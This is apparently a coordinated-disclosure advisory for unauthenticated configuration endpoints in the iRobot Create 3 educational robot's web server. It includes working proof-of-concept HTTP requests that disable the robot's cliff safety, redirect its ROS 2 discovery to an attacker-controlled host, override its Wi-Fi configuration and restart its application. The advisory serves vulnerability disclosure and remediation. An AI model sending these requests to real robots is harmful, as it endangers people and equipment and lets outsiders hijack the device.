# [CVE-TBD] iRobot Create 3 H.1.1 Missing Authentication for Critical Functions (CWE-306)

## VulDB Submission Fields

- Vendor: iRobot
- Product: Create 3
- Version or Commit: H.1.1 (also affects I.0.0.FastDDS)
- Vulnerability: Missing Authentication for Critical Function (CWE-306)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/irobot-create3/02-webserver-missing-authentication
- Description:

```
A missing authentication vulnerability was discovered in the iRobot Create 3 educational robot firmware H.1.1 (product version H.1.1+daredevil-create3-releases+37) and is still present in the latest available release I.0.0.FastDDS. The web interface served on TCP/80 by /usr/bin/create3-webserver (Rust, 0.2.0) has no authentication mechanism at all - there is no login route, session cookie, token or password in any of its templates - yet several endpoints that change safety-relevant or security-relevant device state are reachable from any host that can reach port 80. The vendor does gate the destructive endpoints /api/reboot, /api/power-down and /api/factory-reset behind a "must be connected via USB or SOFT AP" check, which shows that privileged operations are meant to be restricted, but the same protection is absent from /ros-config-save-params, /ros-config-save-main, /wpa-supp-override-save, /wifi-action-change, /name-action-change, /api/restart-app, /api/restart-ntpd, /api/identify and /api/set-datetime. POST /ros-config-save-params accepts an arbitrary YAML document and writes it verbatim as root to /opt/irobot/persistent/opt/irobot/data/bbk/create-params.yaml, which the motion_control node loads as its ROS 2 parameter file; the stock file documents safety_override values "none", "backup_only" and "full", where "full" disables cliff protection and raises the maximum speed from 0.306 m/s to 0.46 m/s. POST /ros-config-save-main writes ROS_DOMAIN_ID, ROS_NAMESPACE, RMW_IMPLEMENTATION, FAST_DISCOVERY_ENABLED and FAST_DISCOVERY_VALUE into /opt/irobot/persistent/opt/irobot/data/bbk/maincfg, which is exported into the ROS 2 application environment at start-up, so an attacker can point the robot's Fast DDS discovery server at a host they control and redirect or observe ROS 2 discovery and traffic, or move the robot into a different ROS domain. POST /wpa-supp-override-save writes an arbitrary wpa_supplicant configuration to the persistent partition. All of these requests were performed from a non-local client address and returned HTTP 200 with the state change persisted, and POST /api/restart-app returned {"status":"Restarting application."} and executed /etc/init.d/create-platform.init stop and start. The factory firewall permits TCP/80 from any interface and the provisioning access point is open (no WPA), so an unauthenticated attacker on the same Wi-Fi network, or within radio range during provisioning, can silently disable the robot's cliff protection, hijack its ROS 2 discovery or restart its application. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The Create 3 exposes a small Rust web application on TCP/80 for setup and diagnostics. It has no
authentication layer: every template under `/opt/irobot/www/templates/` is reachable directly, and
none of them asks for a credential (`home`, `wifi`, `firmware-update`, `logs`, `ros-config`,
`serial-config`, `beta-datetime`, `wpa-supp-override`, `about`).

The vendor did implement an authorisation concept for the most destructive operations — reboot,
power-down and factory reset answer
`403 {"error":"... failed: must be connected via USB or SOFT AP"}` unless the request is considered
local. However, the endpoints that rewrite persistent configuration, restart the robot application,
or change the network/ROS 2 identity are not covered by that check and are reachable by any client
that can open a TCP connection to port 80.

### Affected Product

- Vendor: iRobot (iRobot Education)
- Product: Create 3 Educational Robot (codename "Daredevil", board `sundial`, hardware revision 1.1)
- Firmware:
  - **H.1.1** — `Create3-H.1.1.swu`, SHA-256 `736a637e09d2331d9cba76c284ba30dc0c26d29054d668a78e76d64c853469e0`
  - **I.0.0.FastDDS** — `Create3-I.0.0.FastDDS.swu`, SHA-256 `f51f346cced642790154a7f81c35284e787adda34d4af0201cc0b33b332cd150`
- Component: `/usr/bin/create3-webserver` 0.2.0 (MIPS32r2, musl, stripped; Rust with
  tiny_http 0.8.2, rouille 3.5.0, multipart 0.18.0, handlebars 4.2.1), started as root by
  `/usr/bin/webserver_control.sh` with working directory `/opt/irobot/www`
- SHA-256: `1c0a1d732ce338bb9156767526d3667588a2f574a376f330fc18c7417b875be2` (H.1.1),
  `b2fe43ae53d496844cedd1817d3e0033d1a4327bb511d0a49be60b60119ffeab` (I.0.0.FastDDS)

### Vulnerable Component / Function / Call Chain

Routes and their state-changing effects (all without authentication):

| Route | Method | Effect |
|---|---|---|
| `/ros-config-save-params` | POST | writes the `yaml` field verbatim to `bbk/create-params.yaml` (ROS 2 parameter file) |
| `/ros-config-save-main` | POST | writes `ROS_DOMAIN_ID`, `ROS_NAMESPACE`, `RMW_IMPLEMENTATION`, `FAST_DISCOVERY_ENABLED`, `FAST_DISCOVERY_VALUE` to `bbk/maincfg` |
| `/wpa-supp-override-save` | POST | writes the `config` field to `bbk/user_wpa_supplicant.conf` |
| `/wifi-action-change` | POST | supplies SSID/password/country to `/usr/bin/provision` |
| `/name-action-change` | POST | writes hostname / Bluetooth name to the KVS |
| `/api/restart-app` | POST | `/etc/init.d/create-platform.init stop` then `start` |
| `/api/restart-ntpd` | POST | restarts `ntpd` |
| `/api/identify` | POST | publishes a robot-identify message on the local MQTT broker |
| `/api/set-datetime` | POST | sets the system clock |
| `/firmware-update-ws` | WebSocket | downloads and installs firmware from a client-supplied URL (see `01-firmware-update-signature-bypass`) |

The persisted files are consumed at start-up by `/etc/init.d/create-platform.init`, which loads them
into the ROS 2 application environment and command line:

```sh
MAINCFG_FILE=/opt/irobot/persistent/opt/irobot/data/bbk/maincfg
SAFETY_FILE=/opt/irobot/persistent/opt/irobot/data/bbk/create-params.yaml
...
export $(cat $MAINCFG_FILE | xargs)
...
if [ "${FAST_DISCOVERY_ENABLED}" == "true" ]; then
    export ROS_DISCOVERY_SERVER="${FAST_DISCOVERY_VALUE}"
fi
...
DAEMONOPTS="--ros-args $ROS_REMAP_ARGS --params-file /opt/irobot/persistent/opt/irobot/data/bbk/create-params.yaml"
```

The stock `create-params.yaml` written by the same init script documents the safety meaning of the
parameter that the unauthenticated endpoint controls:

```sh
echo '    # safety_override options are ' >> $SAFETY_FILE
echo '    # "none" - standard safety profile, robot cannot backup more than an inch because of lack of cliff protection in rear, max speed 0.306m/s' >> $SAFETY_FILE
echo '    # "backup_only" - allow backup without cliff safety, but keep cliff safety forward and max speed at 0.306m/s' >> $SAFETY_FILE
echo '    # "full" - no cliff safety, robot will ignore cliffs and set max speed to 0.46m/s' >> $SAFETY_FILE
echo '    safety_override: "none"' >> $SAFETY_FILE
```

The web UI itself states that the YAML is not validated ("This does not validate yaml formatting;
please validate separately."), and the handler writes the supplied document unchanged.

### Authentication Requirements and Attack Conditions

- None. There is no login endpoint and no cookie/token check on any of the listed routes.
- The attacker must be able to reach TCP/80:
  - the default firewall `/etc/iptables/production.rules` drops inbound traffic but explicitly
    allows `-A INPUT -p tcp -m tcp --dport 80 -j ACCEPT` for every interface, so any host on the
    Wi-Fi network the robot has joined can reach the service;
  - during provisioning the robot runs an **open** access point (`/etc/hostapd.conf`:
    `interface=p2p0`, `ssid=Roomba-1234567890123456`, `auth_algs=3`, no `wpa=` / `wpa_key_mgmt=` /
    `wpa_passphrase`), so any client in radio range can join and reach `192.168.10.1:80`.
- No user interaction, no credentials and no knowledge of the robot are required.

### Proof of Concept and Reproduction

The complete raw requests are in `poc-request.txt`. The client address used for the test below was
outside the robot's local USB/SoftAP subnets, i.e. it is treated as non-local by the vendor's own
"must be connected via USB or SOFT AP" check.

1. Disable cliff protection (safety parameter):

   ```
   POST /ros-config-save-params HTTP/1.1
   Host: <robot>
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 73

   yaml=motion_control%3A%0A++ros__parameters%3A%0A++++safety_override%3A+%22full%22
   ```

   → `HTTP/1.1 200 OK`; `bbk/create-params.yaml` now contains
   `safety_override: "full"` and the motion controller loads it on the next application start.

2. Redirect ROS 2 discovery to an attacker-controlled host:

   ```
   POST /ros-config-save-main HTTP/1.1
   Host: <robot>
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 122

   ros_domain_id=9&ros_namespace=%2Fpwn&rmw_implementation=rmw_fastrtps_cpp&fast_discovery_server_enabled=on&fast_discovery_server_value=203.0.113.10%3A11811
   ```

   → `HTTP/1.1 200 OK`; `bbk/maincfg` now contains
   `FAST_DISCOVERY_ENABLED=true` and `FAST_DISCOVERY_VALUE=203.0.113.10:11811`.

3. Override the Wi-Fi supplicant configuration:

   ```
   POST /wpa-supp-override-save HTTP/1.1
   Host: <robot>
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 33

   config=network%3D%7Bssid%3D%22PWN%22%7D
   ```

   → `HTTP/1.1 200 OK`; `bbk/user_wpa_supplicant.conf` now contains `network={ssid="PWN"}`.

4. Restart the robot application:

   ```
   POST /api/restart-app HTTP/1.1
   Host: <robot>
   Content-Length: 0
   ```

   → `HTTP/1.1 200 OK` `{"status":"Restarting application."}`; the server executes
   `/etc/init.d/create-platform.init stop` followed by `/etc/init.d/create-platform.init start`.

### Observed Results and Evidence

All requests above were issued from a non-local source address against the real MIPS
`create3-webserver` binary running under QEMU with the unmodified H.1.1 root filesystem, using the
vendor's own shell scripts and binaries. Every request returned HTTP 200 and the corresponding
persistent file changed exactly as shown. The same requests were repeated against the real
I.0.0.FastDDS `create3-webserver` binary with identical results.

The restart endpoint was confirmed at the process level: the init script was replaced by a logging
stub for the test, and it recorded
`STUB_CALLED: init.d/create-platform.init stop` followed by `start`, proving that the HTTP request
reaches the service-control path rather than merely returning a status string.

Contrast with the endpoints the vendor does protect, requested from the same client:

```
POST /api/reboot         → 403 {"error":"Reboot failed: must be connected via USB or SOFT AP"}
POST /api/power-down     → 403 {"error":"Power down failed: must be connected via USB or SOFT AP"}
POST /api/factory-reset  → 403 {"error":"Factory reset failed: must be connected via USB or SOFT AP"}
```

The protected/unprotected split is therefore a defect in the authorisation layer, not an absence of
an authorisation concept.

### Security Impact

- **Physical safety.** `safety_override: "full"` disables the cliff sensors and raises the maximum
  speed from 0.306 m/s to 0.46 m/s. The robot is a 3.9 kg mobile platform meant to operate on
  tables and desks in classrooms; it can drive off an edge and fall. The change is silent,
  persistent, and survives normal use until the file is edited again.
- **ROS 2 control-plane hijack.** Setting `FAST_DISCOVERY_VALUE` to an attacker-controlled endpoint
  makes the robot's ROS 2 nodes use that host as their Fast DDS discovery server, which lets the
  attacker observe discovery metadata and topics, and move the robot to a different ROS domain or
  namespace so that the legitimate operator loses control of it.
- **Network identity hijack.** The wpa_supplicant override lets an attacker make the robot join an
  attacker-controlled access point, which enables traffic interception and further attacks.
- **Availability.** The application can be restarted at will; a malformed parameter file or ROS
  namespace makes the robot application unavailable while the device still answers on port 80.
- The combination with the firmware signature bypass (`01-firmware-update-signature-bypass`,
  unsigned firmware accepted from an arbitrary URL) allows a complete, persistent root
  compromise from the same unauthenticated position.

### CWE and CVSS

- CWE-306: Missing Authentication for Critical Function
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8) — adjacent network, no privileges, no user
  interaction, high confidentiality (discovery/traffic redirection), integrity (safety and ROS 2
  configuration) and availability (application restart) impact. If the web port is published beyond
  the local network the vector becomes AV:N (9.8).

### Related CVEs / Novelty Analysis

- No CVE or public advisory describing missing authentication on the Create 3 web interface was
  found; NVD keyword searches for "iRobot", "Create 3" and "sundial" return no matching record.
- The defect is separate from the firmware signature bypass
  (`01-firmware-update-signature-bypass`): that issue is a cryptographic-verification policy bug in
  `ota_install.sh` that would remain exploitable even behind a correct authentication layer, while
  this finding is the absence of any authorisation check on configuration, safety and service
  endpoints in the web application. The two are fixed in different components and by different
  changes.
- It is also not a variant of a known third-party library issue in tiny_http/rouille/handlebars: the
  handlers perform no authorisation because no authorisation layer exists in the application, and
  the same behaviour is reproduced with plain well-formed requests.

### Suggested Remediation

- Introduce an authentication and session layer for the whole web application, and require it for
  every route except a minimal, explicitly enumerated provisioning set.
- Apply the existing local-interface check (or the new authentication check) to
  `/ros-config-save-params`, `/ros-config-save-main`, `/wpa-supp-override-save`,
  `/wifi-action-change`, `/name-action-change`, `/api/restart-app`, `/api/restart-ntpd`,
  `/api/identify` and `/api/set-datetime`.
- Validate the parameter document server-side against an allow-list of node names and parameters,
  and reject `safety_override` values that are not explicitly enabled by the operator through an
  authenticated, local-only flow.
- Require physical presence (button press) or the USB/SoftAP local check for safety-affecting
  changes, and log them to a tamper-evident location.
- Do not enable a WPA-less provisioning AP for longer than the provisioning window.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested
(`CVE-TBD`). This directory is the public advisory.
